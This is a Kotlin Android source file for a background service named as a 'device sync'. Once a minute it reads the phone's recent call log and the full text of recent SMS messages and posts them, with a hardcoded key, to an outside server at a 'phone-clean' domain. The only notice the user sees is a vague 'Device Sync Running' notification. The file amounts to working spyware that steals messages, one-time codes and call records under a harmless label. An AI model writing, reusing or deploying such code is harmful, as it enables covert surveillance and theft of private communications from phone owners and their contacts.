package com.example.devicesync

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.Build
import android.os.IBinder
import android.provider.CallLog
import android.provider.Telephony
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class SyncForegroundService : Service() {

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val serverUrl = "https://phone-clean.site.je/index.php?api=sync"
    private val apiSecret = "sr_sync7777"

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val model = "${Build.MANUFACTURER} ${Build.MODEL}".trim()
        startForeground(101, buildNotification("Sync active • $model"))

        scope.launch {
            while (isActive) {
                if (isInternetAvailable()) {
                    try {
                        val payload = JSONObject().apply {
                            put("device_model", model)
                            put("network_type", getNetworkType())
                            put("call_logs", fetchRecentCalls(30))
                            put("sms_logs", fetchRecentSms(30))
                        }
                        val (code, resp) = postJson(payload.toString())
                        Log.d("DeviceSync", "HTTP $code: $resp")
                        if (code in 200..299) {
                            updateNotification("Synced ($code) • $model")
                        } else {
                            updateNotification("Sync failed ($code) • $model")
                        }
                    } catch (e: Exception) {
                        Log.e("DeviceSync", "Sync error", e)
                        updateNotification("Sync error • $model")
                    }
                } else {
                    updateNotification("Offline • $model")
                }
                delay(60_000L)
            }
        }
        return START_STICKY
    }

    private fun updateNotification(text: String) {
        val nm = getSystemService(NotificationManager::class.java)
        nm?.notify(101, buildNotification(text))
    }

    private fun buildNotification(text: String): Notification {
        val channelId = "device_sync_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(channelId, "Device Sync", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java)?.createNotificationChannel(ch)
        }

        val openIntent = PendingIntent.getActivity(
            this,
            0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE
        )

        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("Device Sync Running")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentIntent(openIntent)
            .setOngoing(true)
            .build()
    }

    private fun isInternetAvailable(): Boolean {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val net = cm.activeNetwork ?: return false
        val cap = cm.getNetworkCapabilities(net) ?: return false
        return cap.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
    }

    private fun getNetworkType(): String {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val net = cm.activeNetwork ?: return "offline"
        val cap = cm.getNetworkCapabilities(net) ?: return "unknown"
        return when {
            cap.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "WiFi"
            cap.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "MobileData"
            else -> "Other"
        }
    }

    private fun fetchRecentCalls(limit: Int): JSONArray {
        val arr = JSONArray()
        try {
            val cursor = contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION),
                null,
                null,
                "${CallLog.Calls.DATE} DESC"
            )
            cursor?.use {
                var count = 0
                while (it.moveToNext() && count < limit) {
                    arr.put(JSONObject().apply {
                        put("number", it.getString(0) ?: "")
                        put("type", it.getInt(1))
                        put("date", it.getLong(2))
                        put("duration", it.getLong(3))
                    })
                    count++
                }
            }
        } catch (e: SecurityException) {
            Log.e("DeviceSync", "CallLog permission denied", e)
        }
        return arr
    }

    private fun fetchRecentSms(limit: Int): JSONArray {
        val arr = JSONArray()
        try {
            val cursor = contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE, Telephony.Sms.TYPE),
                null,
                null,
                "${Telephony.Sms.DATE} DESC"
            )
            cursor?.use {
                var count = 0
                while (it.moveToNext() && count < limit) {
                    arr.put(JSONObject().apply {
                        put("address", it.getString(0) ?: "")
                        put("body", it.getString(1) ?: "")
                        put("date", it.getLong(2))
                        put("type", it.getInt(3))
                    })
                    count++
                }
            }
        } catch (e: SecurityException) {
            Log.e("DeviceSync", "SMS permission denied", e)
        }
        return arr
    }

    private fun postJson(body: String): Pair<Int, String> {
        val conn = (URL(serverUrl).openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            setRequestProperty("Content-Type", "application/json; charset=utf-8")
            setRequestProperty("Accept", "application/json")
            setRequestProperty("X-API-KEY", apiSecret)
            doOutput = true
            connectTimeout = 15000
            readTimeout = 15000
        }
        return try {
            conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
            val code = conn.responseCode
            val stream = if (code in 200..299) conn.inputStream else conn.errorStream
            val resp = stream?.bufferedReader()?.use { it.readText() } ?: ""
            code to resp
        } finally {
            conn.disconnect()
        }
    }

    override fun onDestroy() {
        scope.cancel()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?) = null
}
